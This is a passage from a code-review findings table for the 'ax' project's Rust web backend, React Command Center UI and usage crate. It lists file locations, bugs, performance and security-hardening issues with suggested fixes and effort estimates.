| M043 | `crates/ax-web/src/node_tracker.rs:62` | Every graph request loads all node ids into a new HashSet | Track creation in SQL instead (compare max(rowid) or a created_at/first_seen column, or reuse graph_node_versions.valid_from), or at least skip the snapshot when the `graph` fingerprint from changes.rs is unchanged. Drop… | M |
| M044 | `crates/ax-web/src/policy.rs:1490` | policy.rs is very large, duplicates each handler for rules and skills, and reports wrong details | Split into modules (crud, review, package, relocate). Make the handlers generic over a PolicyKind. Return typed errors from the store. Take the path from the saved document's source_path. | L |
| M045 | `crates/ax-web/src/policy_share.rs:195` | Process environment is modified from a request handler | Keep the client id in shared state (or re-read it from the config file that was just written) and pass it to ax_share explicitly instead of through the environment. | S |
| M046 | `crates/ax-web/src/queries.rs:1` | Several large modules in this chunk have no tests | Add an in-memory SQLite fixture for queries.rs (filters, FTS input with punctuation, origin scoping, limits). Add one table-driven router test that opens a read-only hub and asserts every non-GET route in this chunk retu… | L |
| M047 | `crates/ax-web/src/queries.rs:266` | Every graph request loads the whole edges table into memory | Filter in SQL: insert the selected ids into a temp table or pass them as one JSON parameter and join with json_each(?) on source and target. Do the same for the id list in get_graph_for_ids. | M |
| M048 | `crates/ax-web/src/replication_setup.rs:540` | Saved settings files are indexed with projects[0] without validation | Use .first() and return a 4xx "Invalid node settings", or validate in read_saved / remote_host::read so every caller gets a checked value. | S |
| M049 | `crates/ax-web/src/savings.rs:55` | Usage import and pricing sync run in read-only mode | Pass the hub state into these routes and return 403 when readonly; run tokenize in spawn_blocking with a body size limit. | S |
| M050 | `crates/ax-web/src/share_auth.rs:105` | Share token check is not constant-time and failed attempts are not limited | Compare with a constant-time function (subtle::ConstantTimeEq) and add a small per-peer failure limit; audit failed client-credential attempts. | S |
| M051 | `crates/ax-web/src/ship.rs:223` | The evaluating flag stays set forever if evaluate panics | Hold a small drop guard that resets the AtomicBool, or await the JoinHandle in a supervisor task and reset the flag and publish ShipEvent::Error when it reports a panic. | S |
| M052 | `crates/ax-web/src/sonar_proxy.rs:349` | Host fallback can mark the credential cache ready with an empty Authorization header | In set_host, only update the host when the cache is ready; otherwise leave ready false so proxy_credentials rebuilds both values. | S |
| M053 | `crates/ax-web/src/sonar_proxy.rs:623` | Command Center cookies are forwarded to the SonarQube host | Filter the Cookie header so only SonarQube's own cookies (JWT-SESSION, XSRF-TOKEN) are forwarded. | S |
| M054 | `crates/ax-web/src/vault_folders.rs:260` | Manual sync imports folders that have indexing off, and sync can pair one project's folder with another project's database | Return 409 from post_sync when index is false. Take root and pool from one read guard and pass the pool into sync_one; in schedule_resync skip the sync if the hub's root no longer equals the captured root. Write the conf… | S |
| M055 | `crates/ax-web/src/web_auth.rs:104` | All database and crypto errors are discarded without logging | Add one helper that logs the source error with tracing::error! and returns the public message; log failed audit writes. Split the module into session, password, passkey, recovery and gate files. | M |
| M056 | `crates/ax-web/src/web_auth.rs:166` | trusted_local_mode only accepts http://localhost:, so a valid 127.0.0.1 origin makes login impossible to enable | Parse the configured origin and accept every loopback host that parse_origin accepts (reuse one helper for both). | S |
| M057 | `crates/ax-web/src/web_auth.rs:379` | Passkey ceremony store is wiped when it reaches 1000 entries | Evict the oldest entries instead of clearing, and rate-limit ceremony creation per peer. | S |
| M058 | `crates/ax-web/src/web_auth.rs:638` | Login identity matches id, email or display name with LIMIT 1 and no ordering | Match on unique keys only (id or email), or order deterministically by exact-id, then email, then display name and reject ambiguous display-name matches. | S |
| M059 | `crates/ax-web/src/web_auth.rs:1386` | Gate resolves the session twice and loads all members on every API request | Return id and role from one joined query, call it once, and update last_seen_at only when it is older than e.g. 60 seconds. | S |
| M060 | `crates/ax-web/src/workspace.rs:168` | Blocking filesystem work inside async handlers, and GET /current writes the config on every call | Wrap the directory scan and the purge in spawn_blocking (as switcher_projects already does), and touch the recent list only on open/switch, not on every read. | S |
| M061 | `crates/ax-web/src/workspace.rs:372` | Init stream can hang: output pump stops on invalid UTF-8, no timeout, child not tied to the request | Use one generic pump over `impl AsyncRead` that reads with read_until and String::from_utf8_lossy; set kill_on_drop(true), add a generous timeout, and reject a second init for a path that is already running. | S |
| M062 | `crates/ax-web/src/workspace.rs:587` | forget_global_project_row hard-codes ~/.ax/global.db and builds the SQLite URL by string | Resolve the path with global_db_path() and open it with ax_global_db::open_pool(path, false). | S |
| M063 | `crates/ax-web/src/workspace_state.rs:476` | Policy dedup test always sleeps five seconds and cannot observe a late mutation | Extract the single dedup step into a function that returns its report; call it directly in the test and assert both the report contents and the unchanged row count, with no sleeps. | S |
| M064 | `crates/ax-web/tests/changes_feed.rs:85` | Change-feed tests depend on fixed wall-clock windows | Use tokio's paused clock with explicit advance, or expose the feed's poll step so the test can drive it; otherwise poll until the event arrives with a long upper bound instead of a fixed window. | M |
| M065 | `crates/ax-web/tests/dav_vault.rs:21` | Some test files isolate HOME but not AX_GLOBAL_DB | Share one test helper (tests/common) that sets HOME, AX_HOME_DIR and AX_GLOBAL_DB to the temp dir, and use it in every integration test file; this also removes the six near-identical `isolate` copies. | S |
| M066 | `crates/ax-web/tests/hub_smoke.rs:15` | Only test of WebHub::switch silently passes when the fixture is missing, and runs against the real home | Build two temp projects with ax_db::Database::open under an isolated HOME (as the other test files do), switch between them, assert the served project_root and that a second switch works; add handler tests for mkdir name… | M |

### Command Center UI (pages, components) (55)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M067 | `crates/ax-web/web-ui/src/components/AccessSettingsSection.tsx:150` | A newly issued token is erased by the next action, and password errors are hidden behind the modal | Keep issuedToken until the user dismisses it (or confirms it was copied) and render the error inside the password modal. | S |
| M068 | `crates/ax-web/web-ui/src/components/ActivityHeatmap.tsx:132` | Streak calculation breaks on daylight-saving days | Use Math.round on the day difference, or compare ISO date strings by stepping a cursor with setDate as the 'current streak' loop already does. | S |
| M069 | `crates/ax-web/web-ui/src/components/ForceGraphCanvas.tsx:245` | Any settings change restarts the simulation; draw does avoidable work every frame | Make restart depend only on the force-related settings and the filter result; redraw only for display settings. Cache theme colours (refresh on theme change) and label widths per node, and stop the pulse loop when the si… | M |
| M070 | `crates/ax-web/web-ui/src/components/ForceGraphCanvas.tsx:389` | Canvas drag state is not cleared on pointercancel and can outlive a node list change | Handle onPointerCancel/onLostPointerCapture the same way as pointer up, guard `n` before use, and reset drag.current in restart(). | S |
| M071 | `crates/ax-web/web-ui/src/components/HoverTip.tsx:54` | HoverTip adds a second tab stop around already focusable children | Make the wrapper focusable only when the child is not (prop `focusable`, default false for interactive children), rely on focus bubbling for show/hide, and add aria-describedby. Consider roving tabindex with arrow keys f… | S |
| M072 | `crates/ax-web/web-ui/src/components/LinkPicker.tsx:16` | Link target cache is never invalidated for the lifetime of the page | Clear the cache on policy save/delete and on WORKSPACE_SWITCHED (or refetch when the picker opens and the cache is older than a few seconds); retry when the previous result was 'error'. | S |
| M073 | `crates/ax-web/web-ui/src/components/LinkedBody.tsx:39` | Item links are not refetched after a save and show the previous item's links while loading | Accept a `version`/saved-tick argument that the workspaces bump after a successful save, and reset links to null when `key` changes. | S |
| M074 | `crates/ax-web/web-ui/src/components/McpTraceLive.tsx:1645` | Inspector Previous/Next buttons are disabled at the wrong ends | Derive both disabled states from the same source selectNeighbor uses (index in displayEntries / visibleRowIds). | S |
| M075 | `crates/ax-web/web-ui/src/components/MemoryDiffHover.tsx:6` | Diff cache grows without bound and never expires | Use a small LRU (for example 30 entries) and skip caching, or add a short TTL, when no commit hash is part of the key. | S |
| M076 | `crates/ax-web/web-ui/src/components/MemoryDiffHover.tsx:150` | Keyboard activation inside the diff popup is swallowed by the anchor's key handler | In onKeyDown and onClick, return early unless `event.target === event.currentTarget` (or the target is outside popupRef). | S |
| M077 | `crates/ax-web/web-ui/src/components/MobileDetailLayer.tsx:35` | Whole-document MutationObserver runs a layout-forcing query on every DOM change | Coalesce updates with requestAnimationFrame (one pending flag), or have the panels register themselves through a small context instead of DOM scanning. | S |
| M078 | `crates/ax-web/web-ui/src/components/PolicyShareSettingsSection.tsx:291` | Device-flow polling can overlap and saves a stale config snapshot | Use a self-rescheduling setTimeout (next poll only after the previous settles) with an `inFlight`/`done` guard, and read the current config from a ref. | S |
| M079 | `crates/ax-web/web-ui/src/components/PolicyShareSettingsSection.tsx:549` | Save-on-change paths leave unhandled rejections and steal focus | Do not rethrow from persist (return a boolean) or add catches at the call sites; show an error for refreshStatus. Use a separate `saving` indicator that does not disable the text inputs. | S |
| M080 | `crates/ax-web/web-ui/src/components/PolicySkillInlineWorkspace.tsx:44` | Large duplicated components: rule/skill workspaces, four resize handles, 1800-line McpTraceLive | Extract a shared usePolicyDoc hook and a shared properties form; replace the four handles with one `useDragResize({key,min,max,apply})` hook using pointer events and arrow-key support; split McpTraceLive into a data hook… | L |
| M081 | `crates/ax-web/web-ui/src/components/ProjectBrowserModal.tsx:94` | Failed or out-of-order browse leaves the footer actions aimed at a folder that is not shown | Keep a separate `requestedPath` and only commit `browsePath`/`entries`/`browseInitialized` together from a successful response; ignore responses whose sequence number is not the latest; on failure restore the draft to th… | M |
| M082 | `crates/ax-web/web-ui/src/components/RemoteHostSetup.tsx:36` | A single failed poll leaves the host marked as failed until the next action | Clear `error` when a poll succeeds (track whether the error came from polling or from an action), and keep action errors separate from poll errors. | S |
| M083 | `crates/ax-web/web-ui/src/components/RemoteMcpSettingsSection.tsx:71` | Authorization URL is assigned to a same-origin popup without a scheme check | Parse the URL client-side and only navigate when `protocol` is `https:` (or `http:` for loopback); otherwise close the popup and show an error. Enforce the same rule in the backend. | S |
| M084 | `crates/ax-web/web-ui/src/components/ReplicationSetup.tsx:213` | Settings components are written as single very long JSX lines | Format these files with the project formatter, split each modal into its own component with a small state hook, move inline async handlers into named functions, and consolidate the fetch wrappers into one helper. | M |
| M085 | `crates/ax-web/web-ui/src/components/SecuritySettingsSection.tsx:54` | Auth-changed events and form resets run even when the request failed | Have `execute` return a boolean (or rethrow) and gate the event dispatch and field reset on it; run `reload()` in its own try so a refresh failure does not mask a successful action. | S |
| M086 | `crates/ax-web/web-ui/src/components/SessionHop.tsx:7` | Spec catalog is cached for the lifetime of the page, including failures | Drop the cache on `WORKSPACE_SWITCHED` and on the `specs` live topic, do not cache rejected or non-OK responses, or give the cache a short TTL. | S |
| M087 | `crates/ax-web/web-ui/src/components/SkillCatalogBar.tsx:41` | Audit request and summary logic is written three times in a component file | Extract one `runAudit(kind, name)` plus `summarizeAudit(report, security)` into a policy audit module and call it from all three places; strip or escape `<`/`>` in evidence before building the brief. | M |
| M088 | `crates/ax-web/web-ui/src/components/SkillCatalogBar.tsx:350` | Catalog search via Enter skips the guards and trusts the response shape | Share one guard (`busy \|\| query.trim().length < 2`) between button and Enter, tag requests with a sequence number, validate that the body is an array and default `installs` to 0, and revert the toggle when the settings P… | S |
| M089 | `crates/ax-web/web-ui/src/components/TokenPathGraph.tsx:597` | Whole chart is rebuilt on every mouse move over a node | Memoize the polyline strings and histogram on `[alts, matched, innerW, innerH, minW, maxW]`, render the tooltip from a ref or a small child component, replace per-node handlers with one delegated handler on the group, us… | M |
| M090 | `crates/ax-web/web-ui/src/components/WorkspacePicker.tsx:59` | WorkspacePicker duplicates ProjectBrowserModal and fetches every folder twice | Extract a `useWorkspaceBrowser()` hook that owns browse/switch/mkdir/init state and error handling, and use it from both components; drive navigation from one place (either the effect or the click handler). | M |
| M091 | `crates/ax-web/web-ui/src/components/continuityPanel.test.ts:5` | Tests assert on source text and CSS strings instead of behaviour | Move the logic worth protecting into pure functions (as done for activityModel and neuralMetrics) and test those; cover layout rules with a rendered check (Playwright or a DOM test) rather than string matching. | M |
| M092 | `crates/ax-web/web-ui/src/components/ui/LabelAutocomplete.tsx:103` | Tabbing through the label filter adds the first suggested label | Only select on Tab when the user has moved the active option or typed a query; otherwise close the menu and let Tab proceed. Add `aria-activedescendant` so the active option is announced. | S |
| M093 | `crates/ax-web/web-ui/src/components/ui/ListColumns.tsx:84` | Each column filter registers four global listeners; resizing writes storage on every pointer move | Attach the listeners only while the filter popover is open (in the `onToggle` handler), and persist/broadcast widths on pointer up while updating local state during the drag. | S |
| M094 | `crates/ax-web/web-ui/src/components/ui/PolicyCalmList.tsx:69` | Non-portal layout branches are unreachable and already inconsistent | Remove the workbench branches (or the `layout` option) and the dead expression, or add a test that renders the non-portal list if it is meant to come back. | M |
| M095 | `crates/ax-web/web-ui/src/index.css:51` | --bp-sm … --bp-ultra tokens are declared but never used | Remove the tokens (keep a comment listing the breakpoints), or adopt postcss-custom-media and define them as @custom-media. | S |
| M096 | `crates/ax-web/web-ui/src/index.css:1701` | Breakpoints mix max-width 899px and 900px, so 900px-wide viewports get mobile and desktop rules together | Normalise the four blocks to `max-width: 899px` and settle on the documented set (640 / 900 / 1200 / 1377 / 1920). | S |
| M097 | `crates/ax-web/web-ui/src/index.css:2242` | Dead theme selectors: data-ax-theme="macos" (19 rules) and "mono" | Delete the macos/mono blocks, or re-add the presets if they are meant to return. | S |
| M098 | `crates/ax-web/web-ui/src/index.css:3417` | About 20 infinite animations have no prefers-reduced-motion override | Add one global block: `@media (prefers-reduced-motion: reduce) { *, *::before, *::after { animation-duration: .01ms !important; animation-iteration-count: 1 !important; transition-duration: .01ms !important; } }` and re-… | S |
| M099 | `crates/ax-web/web-ui/src/index.css:4476` | Roughly 220 class selectors are not referenced by any TS/TSX or e2e file | Run a one-off purge (PurgeCSS in report mode, or the same scan) and delete the confirmed-dead blocks page by page; add the scan to CI as a warning so new dead classes are flagged. | M |
| M100 | `crates/ax-web/web-ui/src/index.css:7748` | Sonar dashboard and policy rows use undefined --surface / --text-primary / --text-muted / --muted | Map to the real tokens: --surface -> --bg-panel, --text-primary -> --text-hi, --text-muted and --muted -> --text-dim. Add a stylelint rule (e.g. stylelint-value-no-unknown-custom-properties with the applyTheme token list… | S |
| M101 | `crates/ax-web/web-ui/src/index.css:11036` | font-family: var(--ff-mono) references a token that does not exist | Delete the unused .sq-project-card* block, or switch to var(--font-mono). | S |
| M102 | `crates/ax-web/web-ui/src/index.css:15989` | Direction and nav colours are fixed dark-theme hex values with no light-theme variant | Define semantic tokens (--dir-in, --dir-out, --dir-internal) with light and dark values (in applyTheme or under html[data-ax-theme="azure-light"]) and reference those. | M |
| M103 | `crates/ax-web/web-ui/src/index.css:16083` | Unused @keyframes mcp-neural-rank next to a rule that disables the animation | Delete the keyframes and the two redundant `animation: none` rules. | S |
| M104 | `crates/ax-web/web-ui/src/index.css:16355` | Logging blade direction dot uses an undefined variable (--dir-color) and never renders | Change to `border: 1.5px solid var(--dir-ink, #8d8d8d)` (the variable the mcp-dir-legend-item--* modifiers actually set). | S |
| M105 | `crates/ax-web/web-ui/src/pages/Graph.tsx:605` | Domain overlay and live-merge responses are applied without checking they are still current | Use a monotonically increasing load generation ref; capture it before each await in `loadDomain` and `mergeLive` and drop the result when it no longer matches. | S |
| M106 | `crates/ax-web/web-ui/src/pages/Graph.tsx:1159` | Selecting a node keeps a full-canvas redraw running every frame | Cache theme colours and the reduced-motion flag (refresh on theme change), stop the pulse loop under `prefers-reduced-motion` or after a few cycles, and ideally draw the pulse on a small overlay canvas. Split the page in… | M |
| M107 | `crates/ax-web/web-ui/src/pages/Memory.tsx:213` | Recall results are applied without a staleness check | Use a request token or compare `qRef.current`/`archiveRef.current` before `setMatches`, and cancel on cleanup. | S |
| M108 | `crates/ax-web/web-ui/src/pages/PolicyRuleEditor.tsx:91` | A failed load leaves an editable blank form for an existing rule or skill | Keep a `loadFailed` state that replaces the form with a retry action, extract one `applyDoc(doc)` helper used by load, restore and cancel, and remove the unused `editing` state in the rule editor. | S |
| M109 | `crates/ax-web/web-ui/src/pages/PolicyRules.tsx:797` | Deleting a global copy has no error handling | Route these through an async helper with try/catch that sets `error` and always reloads the list in `finally`. | S |
| M110 | `crates/ax-web/web-ui/src/pages/PolicySkills.tsx:88` | Rules and Skills pages (and their editors) are near-identical copies | Extract a shared `usePolicyList` hook (selection, blade, groups, menu actions) and a generic policy list page parameterised by kind; move `Toggle`, `SettingRow` and the default ship config into shared modules. | L |
| M111 | `crates/ax-web/web-ui/src/pages/PolicySync.tsx:84` | Live reload overwrites the folder field while the user is typing, and blur saves unchanged values | Keep the text field in separate draft state, save only when the trimmed value differs from the loaded one, and skip applying live reloads to a field that has focus. | S |
| M112 | `crates/ax-web/web-ui/src/pages/Prices.tsx:372` | Clickable table rows cannot be reached or activated from the keyboard | Put a real `<button>` (or link) in the first cell, or add `tabIndex={0}`, `aria-selected` and Enter/Space handling through a shared clickable-row helper. | S |
| M113 | `crates/ax-web/web-ui/src/pages/Savings.tsx:802` | Call detail responses can land on the wrong selected row | Track the requested id in a ref and apply the result only when it still equals the current selection; clear `callDetail` when the selection changes. | S |
| M114 | `crates/ax-web/web-ui/src/pages/Search.tsx:54` | Debounced search applies out-of-order and post-clear responses | Compare against `qNow.current` (or use an AbortController / request counter) before applying results, as the live handler already does. | S |
| M115 | `crates/ax-web/web-ui/src/pages/Settings.tsx:363` | Context budget slider sends one unordered PUT per drag step | Update local state on change and save on pointer-up/blur (or debounce), ignoring responses from superseded requests. | S |
| M116 | `crates/ax-web/web-ui/src/pages/SonarQube.tsx:665` | Iframe onLoad overrides the proxy error state | Only move to 'loaded' from 'loading' (`setIframeState(s => s === 'loading' ? 'loaded' : s)`), and do not mount the iframe until the probe has succeeded. | S |
| M117 | `crates/ax-web/web-ui/src/pages/Specs.tsx:236` | Pages call fetch directly and parse JSON without checking the status | Add typed functions for these endpoints to the existing API modules so status handling, error messages and any auth headers are applied in one place. | M |
| M118 | `crates/ax-web/web-ui/src/pages/Specs.tsx:266` | Switching documents keeps the previous document's revisions and draft until (and unless) the new load succeeds | At the start of each load clear `revisions`, `openVersion`, `draftText` and `dirty` (or keep them keyed by document id and render only when the key matches `selected`), and show an explicit error state instead of 'Loadin… | S |
| M119 | `crates/ax-web/web-ui/src/pages/savingsMetrics.test.ts:5` | Savings helpers are barely tested | Add table-driven tests for `computeInsights` (empty summary, zero graph calls, failures), `dailyReductionPct` (zero and negative cases) and `splitTools`. | S |
| M120 | `crates/ax-web/web-ui/src/pages/savingsMetrics.ts:108` | Tool categories and tooltips are hard-coded lists that drift from the server | Derive the category from the row data (`graph_calls`/savings eligibility) or have the API return a category per tool, and fall back to the list only for descriptions. | S |
| M121 | `crates/ax-web/web-ui/src/pages/specsPage.test.ts:13` | Specs page tests assert on source text, not behaviour | Move the logic worth testing (version selection, dirty guards, route sync, filtering) into pure functions or hooks with unit tests, and add a few render-level tests for the page; keep at most a handful of structural chec… | L |

### Command Center UI (lib, state, API) (39)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M122 | `crates/ax-web/web-ui/e2e/graph-obsidian.spec.ts:40` | Graph specs use fixed sleeps and pixel scanning against live data | Mock /api/graph/stream with a small deterministic graph. Expose a test hook (for example `data-settled` plus node screen positions via a data attribute or `window.__axGraph`) and wait on it with `expect.poll` instead of … | M |
| M123 | `crates/ax-web/web-ui/e2e/list-columns.spec.ts:2` | Identical fixtures and route mocks are copy-pasted across specs | Add e2e/fixtures.ts with shared builders (`mockApi(page, overrides)`, `policyRow()`, `statsStub()`) and one default of 404 for unmocked endpoints. | M |
| M124 | `crates/ax-web/web-ui/e2e/logging-layout.spec.ts:124` | Logging layout spec asserts titles the UI no longer produces | Rewrite the assertions against the current loggingRowView output and add the spec to the mocked CI set (it already mocks every endpoint). | S |
| M125 | `crates/ax-web/web-ui/e2e/memory-files.spec.ts:8` | Spec runs git at import time and requires a specific historical commit | Move the git lookup into `beforeAll` and `test.skip` when the commit is unavailable, or mock /api/memory/*/file-changes and /diff with fixtures so the test needs no repository history. | S |
| M126 | `crates/ax-web/web-ui/e2e/mobile-smoke.spec.ts:93` | 'logging table allows horizontal scroll' asserts nothing | Delete the test, or assert the current behaviour (rows do not overflow horizontally on mobile). Remove the leftover `.mcp-trace-table` CSS. | S |
| M127 | `crates/ax-web/web-ui/playwright.config.ts:3` | E2E suite has no webServer and mixes three incompatible backends | Add a `webServer` entry (vite dev plus a fixture API, or `ax web` on a temp project). Split specs into Playwright projects or tags per backend (`mocked`, `fixture`, `live`). Make `mocked` the default and run it in CI. Gi… | L |
| M128 | `crates/ax-web/web-ui/src/App.tsx:3` | All 19 pages are imported eagerly into the shell | Wrap page components in `React.lazy(() => import('./pages/...'))` under a `<Suspense>` inside the existing ErrorBoundary. Move the page switch into a `routes` table so App.tsx keeps only the shell. | M |
| M129 | `crates/ax-web/web-ui/src/App.tsx:236` | Legacy edit-URL redirect drops origin and projectId | Spread the current route: `applyRoute({ ...route, page: 'policy-rules', ruleEditMode: false, skillEditMode: false }, true)`, and the same for skills. | S |
| M130 | `crates/ax-web/web-ui/src/agentApi.ts:120` | Many API helpers call res.json() without checking res.ok or content type | Export one `request<T>(method, path, body?, init?)` from api.ts that checks res.ok, parses JSON defensively and throws a typed ApiError with status. Route every helper, including passkeys and mcp-reload, through it. | M |
| M131 | `crates/ax-web/web-ui/src/agentApi.ts:244` | About half of agentApi.ts is dead code from the retired Agent page | Delete the unused exports. If the readiness flow is wanted again, rebuild it on one helper that resolves when the stream promise resolves (`.then(finish)`). | S |
| M132 | `crates/ax-web/web-ui/src/agentApi.ts:421` | SSE reader drops a final event without a trailing blank line; parser duplicated | Extract one `readSseJson(body, onEvent)` helper used by both files. Split on /\r?\n\r?\n/, accept `data:` with an optional space, and after `done` process the remaining buffer plus `dec.decode()`. | S |
| M133 | `crates/ax-web/web-ui/src/edgeGlow.test.ts:35` | Source-grep assertions that cannot fail meaningfully | Assert behaviour: a Playwright `toHaveCSS('animation-name', 'none')` check for the glow, and a render or handler-level test for the replay gate. If text checks stay, anchor each regex to a single rule block. | S |
| M134 | `crates/ax-web/web-ui/src/lib/accessApi.ts:6` | accessJson fetches a CSRF token per write and proceeds when it is missing | Validate `typeof csrf === 'string' && csrf` and throw the owner-session error otherwise. Cache the token per page load and refetch once on 403. Put the CSRF header after `init.headers`. | S |
| M135 | `crates/ax-web/web-ui/src/lib/domainLayout.ts:1` | Domain overlay types are declared twice | Keep the types in one module (domainLayout.ts, which is pure) and have api.ts import and re-export them. | S |
| M136 | `crates/ax-web/web-ui/src/lib/graphSettings.ts:123` | Persisted graph settings are merged without validation; storage writes are unguarded | Validate field by field on load (typeof checks, Array.isArray for groups, clamp numbers) and fall back to the default per field. Wrap getItem/setItem in try/catch. | S |
| M137 | `crates/ax-web/web-ui/src/lib/loggingPresentation.ts:30` | loggingRowPresentation is dead code with live tests; two title systems for the same log lines | Remove loggingRowPresentation, DOMAIN_ACTIONS and domainFacts with their tests, or make loggingRowView delegate to them. Update logging-layout.spec.ts to the strings the UI renders. | S |
| M138 | `crates/ax-web/web-ui/src/lib/loggingPresentation.ts:340` | Each Logging row re-parses its log line and JSON payload several times per render | Derive the view once per entry: compute payload, fields, text payloads, meta and row view in parseTraceEntry, or memoize them in a WeakMap keyed by the TraceEntry object. Compute the continuity draft only when the contin… | M |
| M139 | `crates/ax-web/web-ui/src/lib/mcpTrace.ts:647` | Trace classification depends on substring order and misfiles error and CLI lines | Classify on the leading token after the logger prefix (`/^(inbound\|outbound preview\|outbound\|internal\|error\|enrich)\b/`, then `/^(plugin\|lsp\|ship\|...)\b/`), or on the explicit `tool=`/`source=` fields. Stop scanning free… | S |
| M140 | `crates/ax-web/web-ui/src/lib/mcpTrace.ts:747` | isTraceLogLine accepts almost any line because it looks for the substring 'ts=' | Use `/^ts=\d+\s/.test(s)` for the legacy branch. | S |
| M141 | `crates/ax-web/web-ui/src/lib/placePopover.ts:81` | Pinned popovers re-measure layout on every scroll event of any element | Coalesce with requestAnimationFrame (schedule one `place()` per frame and cancel it in cleanup) and mark the listener `{ passive: true, capture: true }`. | S |
| M142 | `crates/ax-web/web-ui/src/lib/policyBodyView.ts:8` | loadBodyView/saveBodyView touch localStorage without a guard although lib/uiStorage exists for that | Implement both functions with loadString/saveString from lib/uiStorage (key 'policy-body-view' under the same 'ax-web-' prefix), keeping the injectable storage parameter only for tests. | S |
| M143 | `crates/ax-web/web-ui/src/lib/pricesUi.ts:35` | Cursor model prices are hard-coded in the UI as a second copy of the backend defaults | Have /api/prices (or the catalog endpoint) include the built-in rows with source 'builtin' and a date, and remove the constant from the UI; mergeCatalog then only needs to de-duplicate. | S |
| M144 | `crates/ax-web/web-ui/src/lib/routes.ts:49` | The page list is maintained by hand in four places | Derive the others from one table: `const PAGE_PATH = {...} as const satisfies Record<string,string>; type Page = keyof typeof PAGE_PATH; const VALID_PAGES = Object.keys(PAGE_PATH) as Page[]`, and build LEGACY_HASH_PAGE f… | S |
| M145 | `crates/ax-web/web-ui/src/lib/sharedEventSource.ts:157` | Generic hub hard-codes the event name 'batch' and reconnects every subscriber when one joins | Replace the name check with an explicit option such as `replaySnapshot: true`, document it, and prefer asking the server for the snapshot through a one-off fetch for the late subscriber instead of resetting the shared st… | M |
| M146 | `crates/ax-web/web-ui/src/lib/sourceHighlight.ts:25` | All 22 highlight.js grammars are bundled eagerly into a single chunk | Make the loaders real: `c: () => import('highlight.js/lib/languages/c')` with an async ensureLanguage that re-renders the line when ready (fall back to escaped text meanwhile), and lazy-load the heavy pages/editors with … | M |
| M147 | `crates/ax-web/web-ui/src/lib/specSession.test.ts:36` | Many tests assert on source text or CSS with regexes instead of behavior | Replace source-grep assertions with behavior tests: export the small pure pieces (route building, the session-hop target, the nav order array) and assert on values; for CSS contracts keep at most one clearly named lint-s… | M |
| M148 | `crates/ax-web/web-ui/src/lib/specWorkspace.ts:141` | Status filter is not applied to a spec's plans when a search text is also set | Always filter the plans by status: `specs.push({ doc: spec.doc, plans: spec.plans.filter((p) => matches(p, '', status)) })`, and add a test with both a needle and a status. | S |
| M149 | `crates/ax-web/web-ui/src/lib/symbolTree.ts:87` | Top-level functions are nested under any type whose name is a substring of their signature | Match on identifier boundaries (`new RegExp('\\b' + escape(name) + '\\b')`), prefer the receiver/return-type position of the signature when the language makes it available, and add tests for containment, same-range order… | S |
| M150 | `crates/ax-web/web-ui/src/lib/themes.ts:19` | Dead theme fields and redundant branches | Remove statusbarBg and bgActive from ThemePreset (or apply them), make loadThemeId read-only and do the one-time migration in initTheme, and either implement the intended 'package newer' default in defaultRestoreAction o… | S |
| M151 | `crates/ax-web/web-ui/src/lib/unifiedDiff.ts:23` | Diff builds a full (rows+1) x (cols+1) LCS table; large specs freeze the tab, and Specs recomputes it on every render | Strip the common leading and trailing lines before running LCS (most revisions differ in a few lines), switch to Myers O(ND) or cap the table and fall back to a whole-file replace hunk above a threshold, compute oldStart… | M |
| M152 | `crates/ax-web/web-ui/src/lib/useLive.ts:26` | Reload debouncer is not cancelled on unmount or topic change | Let createDebouncer return `{ fire, cancel }` (or a function with a `.cancel` property) and call cancel in the effect cleanup next to the unsubscribe. | S |
| M153 | `crates/ax-web/web-ui/src/logFormat.ts:5` | formatLogLine duplicates the line for an out-of-range timestamp and misreads millisecond timestamps | Return the matched text (`match`) in the invalid branch, and treat values above 1e12 as milliseconds (the same rule instantMs in memoryHeadline.ts already uses). Add a small test file for logFormat. | S |
| M154 | `crates/ax-web/web-ui/src/main.tsx:41` | Any `pwa` query parameter enables the service worker, including ?pwa=0 | Use `params.get('pwa') === '1'`, and treat `pwa=0` as an explicit opt-out that also clears 'ax-pwa-optin'. | S |
| M155 | `crates/ax-web/web-ui/src/memoryHeadline.ts:44` | The turn-memory body format is parsed in three places with different rules | Parse once: make splitMemoryBody the single parser (normalize line endings first), and derive the commit count and the conversation key from its result. Longer term, have the API return these fields as structured columns… | S |
| M156 | `crates/ax-web/web-ui/src/pipelineState.ts:35` | Pipeline UI state is derived by regex-matching human-readable log lines | Have the server include structured step/project status in LastRunLog (the same payload the SSE events carry) and keep the log lines for display only. Until then, share the patterns as named constants with the backend tes… | M |
| M157 | `crates/ax-web/web-ui/src/shipApi.ts:128` | Six hand-rolled fetch wrappers with different error rules; several return unvalidated or empty objects as typed data | Add one shared `apiFetch<T>(url, init, validate?)` in lib/ that merges headers correctly, handles 204, turns non-2xx and non-JSON bodies into a typed ApiError (status, message, fields), and optionally runs a shape guard.… | M |
| M158 | `crates/ax-web/web-ui/src/shipApi.ts:267` | POST-stream SSE parser is copy-pasted and drops an unterminated final event | Move one `postSse(url, body, onEvent, signal)` helper into lib/, process the remaining buffer after the read loop (and call decoder.decode() to flush), accept 'data:' with optional space and \r\n, and express the four So… | S |
| M159 | `crates/ax-web/web-ui/src/vaultMount.ts:56` | call() throws a plain object instead of an Error; pickFolderPath dereferences a null body | Define `class MountRequestError extends Error { command: string \| null }` and throw that; in pickFolderPath return null when the body is not an object with a string or null `path`. | S |
| M160 | `crates/ax-web/web-ui/src/workspaceApi.ts:28` | Workspace API calls never check res.ok, including the destructive purge call | Check res.ok and parse defensively (`await res.json().catch(() => null)`), returning `{ ok: false, error: 'HTTP <status>' }` so the existing `ok`/`error` contract holds for every failure. | S |

### ax-usage (38)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M161 | `crates/ax-usage/src/activity.rs:254` | Summary redaction removes ordinary identifiers and misses common secret shapes | Exempt UUID and hex-SHA shapes, redact the token following bearer/authorization/password/secret/api-key markers (':' and ' ' as well as '='), and reuse one shared redaction helper for every log/DB sink. | S |
| M162 | `crates/ax-usage/src/activity.rs:734` | Redaction test accepts either of two outcomes; id collision, failed and incomplete status paths are untested | Assert the exact stored summary ('token=[redacted]'), add a test that records two events back to back with different keys and expects two rows, cover the status and error fields, and clean up the temp directories. | S |
| M163 | `crates/ax-usage/src/context_authority.rs:290` | resolve_context spends the budget in input order, so an earlier advisory item can push out a mandatory rule | Resolve in two passes: all mandatory candidates first, then advisory ones with what remains. Derive the status from one function used by both paths. | S |
